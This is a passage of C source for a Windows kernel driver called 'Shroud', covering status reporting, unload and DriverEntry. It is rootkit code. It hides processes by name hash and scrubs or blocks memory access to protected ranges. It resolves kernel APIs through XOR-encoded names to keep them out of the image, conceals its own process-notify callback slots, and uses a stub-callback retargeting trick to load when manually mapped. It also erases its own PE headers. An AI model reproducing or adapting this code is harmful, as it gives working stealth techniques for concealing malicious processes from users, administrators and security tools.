            if (g_ocean_allowed[i] == caller) { strip = FALSE; break; }
        }
    }
    KeReleaseSpinLock(&g_ocean_protect_lock, irql);
    return strip;
}

static VOID OceanFillStatus(POCEAN_STATUS_RESPONSE Response) {
    RtlZeroMemory(Response, sizeof(*Response));
    Response->Hooked = (ULONG)InterlockedCompareExchange(&g_ocean_hooked, 0, 0);
    Response->DevicePresent = (ULONG)InterlockedCompareExchange(&g_ocean_device_present, 0, 0);
    Response->HookInstalls = (ULONG)InterlockedCompareExchange(&g_ocean_hook_installs, 0, 0);
    Response->ReadRequests = (ULONG)InterlockedCompareExchange(&g_ocean_read_requests, 0, 0);
    Response->ReadRequestsScrubbed = (ULONG)InterlockedCompareExchange(&g_ocean_reads_scrubbed, 0, 0);
    Response->WriteRequestsBlocked = (ULONG)InterlockedCompareExchange(&g_ocean_writes_blocked, 0, 0);
    Response->ZeroedBytesLow = (ULONG)InterlockedCompareExchange64(&g_ocean_zeroed_bytes, 0, 0);
    Response->GetDevResolved = (ULONG)InterlockedCompareExchange(&g_ocean_get_dev_ok, 0, 0);
    Response->LastProbeStatus = (ULONG)InterlockedCompareExchange(&g_ocean_last_status, 0, 0);
    Response->HiddenPidIntercepts = (ULONG)InterlockedCompareExchange(&g_ocean_hidden_intercepts, 0, 0);
    Response->LookupFaultIntercepts = (ULONG)InterlockedCompareExchange(&g_ocean_lookup_fault_intercepts, 0, 0);
    Response->ShadowBytesUsed = (ULONG)InterlockedCompareExchange(&g_ocean_shadow_bytes, 0, 0);
    Response->PhysReadsScrubbed = (ULONG)InterlockedCompareExchange(&g_ocean_phys_reads_scrubbed, 0, 0);
    Response->PhysWritesBlocked = (ULONG)InterlockedCompareExchange(&g_ocean_phys_writes_blocked, 0, 0);
    Response->OtherIoctls = (ULONG)InterlockedCompareExchange(&g_ocean_other_ioctls, 0, 0);
    Response->LastOtherIoctl = (ULONG)InterlockedCompareExchange(&g_ocean_last_other_ioctl, 0, 0);
    Response->HelperIoctls = (ULONG)InterlockedCompareExchange(&g_ocean_helper_ioctls, 0, 0);
    Response->HelperBlocks = (ULONG)InterlockedCompareExchange(&g_ocean_helper_blocks, 0, 0);
    Response->PhysOnDemandRefreshes = (ULONG)InterlockedCompareExchange(&g_ocean_phys_on_demand, 0, 0);
    Response->LoadNotifies = (ULONG)InterlockedCompareExchange(&g_ocean_load_notifies, 0, 0);
    Response->LoadPolls = (ULONG)InterlockedCompareExchange(&g_ocean_load_polls, 0, 0);

    KIRQL irql;
    KeAcquireSpinLock(&g_ocean_protect_lock, &irql);
    ULONG prot = 0;
    for (ULONG i = 0; i < SHROUD_MAX_PROTECTED; i++) {
        if (g_ocean_protected[i].InUse) prot++;
    }
    Response->ProtectedCount = prot;
    Response->AllowedCount = g_ocean_allowed_count;
    KeReleaseSpinLock(&g_ocean_protect_lock, irql);

    KeAcquireSpinLock(&g_ocean_range_lock, &irql);
    ULONG count = 0, shadow_ranges = 0, phys_pages = 0;
    for (ULONG i = 0; i < OCEAN_MAX_RANGES; i++) {
        if (!g_ocean_ranges[i].InUse) continue;
        Response->Ranges[count].Base = g_ocean_ranges[i].Base;
        Response->Ranges[count].Size = g_ocean_ranges[i].Size;
        Response->Ranges[count].Flags = g_ocean_ranges[i].Flags;
        Response->Ranges[count].ProcessId = g_ocean_ranges[i].ProcessId;
        Response->Ranges[count].InUse = 1;
        Response->Ranges[count].ShadowLen = g_ocean_ranges[i].ShadowLen;
        ULONG pages = 0;
        for (ULONG j = 0; j < g_ocean_phys_count; j++) {
            if (g_ocean_phys[j].RangeIndex == i) pages++;
        }
        Response->Ranges[count].PhysPages = pages;
        phys_pages += pages;
        if (g_ocean_ranges[i].ShadowLen > 0) shadow_ranges++;
        count++;
    }
    Response->PhysPagesMapped = phys_pages;
    Response->PhysPagesMissed = g_ocean_phys_missed;
    KeReleaseSpinLock(&g_ocean_range_lock, irql);
    Response->RangeCount = count;
    Response->ShadowRanges = shadow_ranges;
}

#endif // SHROUD_ALLOW_IOCTL

// ---------------------------------------------------------------------------
// Load / unload
// ---------------------------------------------------------------------------

static VOID ShroudWaitForWorkers(VOID) {
    LARGE_INTEGER interval;
    interval.QuadPart = -10LL * 10000;      // 10 ms
    ULONG polls = 0;
    while (InterlockedCompareExchange(&g_work_count, 0, 0) != 0) {
        KeDelayExecutionThread(KernelMode, FALSE, &interval);
        polls++;
        if (polls == 500) interval.QuadPart = -100LL * 10000;   // after ~5 s, poll slower but never unload under a live worker
    }
    // A worker drops g_work_count as its final instruction before returning; let that return retire first.
    interval.QuadPart = -100LL * 10000;
    KeDelayExecutionThread(KernelMode, FALSE, &interval);
}

// Unregister through the kernel API (scans all 64 slots, waits for in-flight callbacks), then
// verify no slot still references the callback in case the API rejected the removal.
static VOID ShroudUnregisterNotify(VOID) {
    if (g_notify_ex && g_set_process_notify_ex != NULL) {
        g_set_process_notify_ex((PVOID)ShroudProcessNotifyEx, TRUE);
        ShroudClearNotifySlot(g_notify_array, (PVOID)ShroudProcessNotifyEx);
        g_notify_ex = FALSE;
    } else if (g_notify_legacy && g_set_process_notify != NULL) {
        g_set_process_notify((PVOID)ShroudProcessNotifyLegacy, TRUE);
        ShroudClearNotifySlot(g_notify_array, (PVOID)ShroudProcessNotifyLegacy);
        g_notify_legacy = FALSE;
    }
    g_notify_array = NULL;
}

static VOID ShroudUnload(PDRIVER_OBJECT DriverObject) {
    UNREFERENCED_PARAMETER(DriverObject);
    InterlockedExchange(&g_unloading, 1);

#if SHROUD_ALLOW_IOCTL
    if (g_device_object != NULL) {
        IoReleaseRemoveLockAndWait(&g_remove_lock, g_device_object);    // drain in-flight IRP handlers
    }
    OceanStopGuard();
#endif

    // Notify callbacks are still registered here, so concurrent exits of hidden processes are still repaired.
    ShroudUnhideAll();

    ShroudUnregisterNotify();

    ShroudWaitForWorkers();

    if (g_ob_handle != NULL) {
        ObUnRegisterCallbacks(g_ob_handle);
        g_ob_handle = NULL;
    }
    g_handle_protect = FALSE;

#if SHROUD_ALLOW_IOCTL
    if (g_device_object != NULL) {
        IoDeleteDevice(g_device_object);
        g_device_object = NULL;
    }
#endif
}

static VOID ShroudInitPoolTag(VOID) {
    LARGE_INTEGER frequency;
    LARGE_INTEGER counter = KeQueryPerformanceCounter(&frequency);
    ULONG seed = (ULONG)counter.LowPart ^ (ULONG)counter.HighPart ^ (ULONG)frequency.LowPart ^
                 (ULONG)(ULONG_PTR)&g_pool_tag ^ (ULONG)(ULONG_PTR)PsGetCurrentProcessId();
    if (seed == 0) seed = 0x9E3779B9UL;
    ULONG tag = 0;
    for (ULONG i = 0; i < 4; i++) {
        tag = (tag << 8) | (RtlRandomEx(&seed) & 0xFF);
    }
    g_pool_tag = (tag != 0) ? tag : (ULONG)SHROUD_POOL_TAG_FALLBACK;
}

NTSTATUS DriverEntry(PDRIVER_OBJECT DriverObject, PUNICODE_STRING RegistryPath) {
    UNREFERENCED_PARAMETER(RegistryPath);

    KeInitializeMutex(&g_ops_mutex, 0);
    KeInitializeSpinLock(&g_table_lock);
    KeInitializeSpinLock(&g_ocean_protect_lock);
    RtlZeroMemory(g_hidden, sizeof(g_hidden));
    g_links_offset = 0;
    g_image_name_offset = 0;
    g_hidden_count = 0;
    g_work_count = 0;
    g_unloading = 0;
    g_notify_ex = FALSE;
    g_notify_legacy = FALSE;
    g_notify_array = NULL;
    g_set_process_notify = NULL;
    g_set_process_notify_ex = NULL;
    g_ob_handle = NULL;
    g_handle_protect = FALSE;
    g_cid_table = NULL;
    g_cid_push_offset = SHROUD_HANDLE_TABLE_PUSH_DEF;

    ShroudInitPoolTag();

    // Resolve optional helpers and the notify setters through encoded names; no dynamically
    // resolved API name appears as plaintext UTF-16 anywhere in the image.
    static const UCHAR encoded_get_image[] = {
        0x0A, 0x29, 0x1D, 0x3F, 0x2E, 0x0A, 0x28, 0x35, 0x39, 0x3F, 0x29, 0x29, 0x13, 0x37, 0x3B,
        0x3D, 0x3F, 0x1C, 0x33, 0x36, 0x3F, 0x14, 0x3B, 0x37, 0x3F
    };
    static const UCHAR encoded_locate_image[] = {
        0x09, 0x3F, 0x16, 0x35, 0x39, 0x3B, 0x2E, 0x3F, 0x0A, 0x28, 0x35, 0x39, 0x3F, 0x29, 0x29,
        0x13, 0x37, 0x3B, 0x3D, 0x3F, 0x14, 0x3B, 0x37, 0x3F
    };
    static const UCHAR encoded_unblock[] = {
        0x1F, 0x22, 0x3C, 0x0F, 0x34, 0x38, 0x36, 0x35, 0x39, 0x31, 0x0A, 0x2F, 0x29, 0x32, 0x16,
        0x35, 0x39, 0x31
    };
    static const UCHAR encoded_exit_called[] = {
        0x0A, 0x29, 0x1D, 0x3F, 0x2E, 0x0A, 0x28, 0x35, 0x39, 0x3F, 0x29, 0x29, 0x1F, 0x22, 0x33,
        0x2E, 0x0A, 0x28, 0x35, 0x39, 0x3F, 0x29, 0x29, 0x19, 0x3B, 0x36, 0x36, 0x3F, 0x3E
    };
    g_get_process_image_name = (SHROUD_GET_IMAGE_FILE_NAME)ShroudResolveEncoded(encoded_get_image, sizeof(encoded_get_image));
    if (g_get_process_image_name == NULL) return STATUS_PROCEDURE_NOT_FOUND;
    g_locate_process_image_name = (SHROUD_LOCATE_IMAGE_NAME)ShroudResolveEncoded(encoded_locate_image, sizeof(encoded_locate_image));
    g_unblock_push_lock = (SHROUD_UNBLOCK_PUSH_LOCK)ShroudResolveEncoded(encoded_unblock, sizeof(encoded_unblock));
    g_exit_process_called = (SHROUD_EXIT_PROCESS_CALLED)ShroudResolveEncoded(encoded_exit_called, sizeof(encoded_exit_called));

    g_links_offset = ShroudDiscoverLinksOffset();
    if (g_links_offset == 0) return STATUS_NOT_FOUND;

    g_image_name_offset = ShroudDiscoverImageNameOffset();

    // Optional: requires ExfUnblockPushLock to wake threads waiting on the handle-entry lock we release.
    if (g_unblock_push_lock != NULL) {
        g_cid_table = ShroudLocateCidTable((PVOID)g_unblock_push_lock, &g_cid_push_offset);
    }
    if (g_cid_table == NULL) {
        VDBG0("CID table not resolved; PID lookups remain visible");
    }

    // Resolve the notify setters through encoded names (the import table carries no notify API names).
    g_set_process_notify_ex = (SHROUD_SET_PROC_NOTIFY)ShroudResolveNotifySetter(TRUE);
    g_set_process_notify = (SHROUD_SET_PROC_NOTIFY)ShroudResolveNotifySetter(FALSE);
    if (g_set_process_notify_ex == NULL || g_set_process_notify == NULL) return STATUS_PROCEDURE_NOT_FOUND;

    NTSTATUS status = g_set_process_notify_ex((PVOID)ShroudProcessNotifyEx, FALSE);
    g_notify_status = status;
    if (NT_SUCCESS(status)) {
        g_notify_ex = TRUE;
        ShroudConcealNotifySlot((PVOID)g_set_process_notify_ex, (PVOID)ShroudProcessNotifyEx);
    } else {
        // Manual-mapped or unsigned images can be refused the Ex callback; the legacy callback has no such gate.
        status = g_set_process_notify((PVOID)ShroudProcessNotifyLegacy, FALSE);
        if (!NT_SUCCESS(status)) {
            // A manually mapped image lives in pool and fails the registrar's loaded-image gate with
            // STATUS_ACCESS_DENIED on both callbacks. Register a harmless exported nt routine
            // (KeGetCurrentIrql: ignores its arguments) to pass the image check, then retarget the
            // allocated callback block to the real legacy routine.
            static const UCHAR encoded_kegetcurrentirql[] = {
                0x11, 0x3F, 0x1D, 0x3F, 0x2E, 0x19, 0x2F, 0x28,
                0x28, 0x3F, 0x34, 0x2E, 0x13, 0x28, 0x2B, 0x36
            };
            PVOID stub = ShroudResolveEncoded(encoded_kegetcurrentirql, sizeof(encoded_kegetcurrentirql));
            if (stub != NULL) {
                NTSTATUS stub_status = g_set_process_notify(stub, FALSE);
                if (NT_SUCCESS(stub_status)) {
                    if (ShroudRetargetNotifyBlock((PVOID)g_set_process_notify, stub, (PVOID)ShroudProcessNotifyLegacy)) {
                        g_notify_legacy = TRUE;
                        ShroudConcealNotifySlot((PVOID)g_set_process_notify, (PVOID)ShroudProcessNotifyLegacy);
                        status = stub_status;
                    } else {
                        g_set_process_notify(stub, TRUE);
                        status = STATUS_ACCESS_DENIED;
                    }
                }
            }
        } else {
            g_notify_legacy = TRUE;
            ShroudConcealNotifySlot((PVOID)g_set_process_notify, (PVOID)ShroudProcessNotifyLegacy);
        }
        if (!g_notify_legacy) return status;
    }

#if SHROUD_PROTECT_HANDLES
    ShroudRegisterObCallbacks();
#endif

#if SHROUD_ALLOW_IOCTL
    status = ShroudCreateControlDevice(DriverObject);
    if (!NT_SUCCESS(status)) {
        ShroudUnregisterNotify();
        if (g_ob_handle != NULL) {
            ObUnRegisterCallbacks(g_ob_handle);
            g_ob_handle = NULL;
        }
        g_handle_protect = FALSE;
        return status;
    }
    OceanStartGuard();
#endif

    // Hide instances already running at load time (name-hash match only; PID 4 is never touched).
    (VOID)ShroudHideByName(SHROUD_TARGET_HASH);

    // Only a real SCM-loaded DRIVER_OBJECT gets DriverUnload; manual mappers pass a zeroed pool block
    // (Type = 0, DriverSection = NULL) and never unload, so leave their buffer untouched beyond this check.
    if (DriverObject != NULL && MmIsAddressValid(DriverObject) &&
        MmIsAddressValid((PUCHAR)DriverObject + sizeof(DRIVER_OBJECT) - 1) &&
        DriverObject->Type == IO_TYPE_DRIVER && (ULONG)DriverObject->Size >= (ULONG)sizeof(DRIVER_OBJECT) &&
        ShroudIsKernelPointer((ULONG_PTR)DriverObject->DriverSection)) {
        DriverObject->DriverUnload = ShroudUnload;
    }

#if SHROUD_ERASE_HEADERS
    ShroudEraseOwnHeaders();
#endif
    return STATUS_SUCCESS;
}
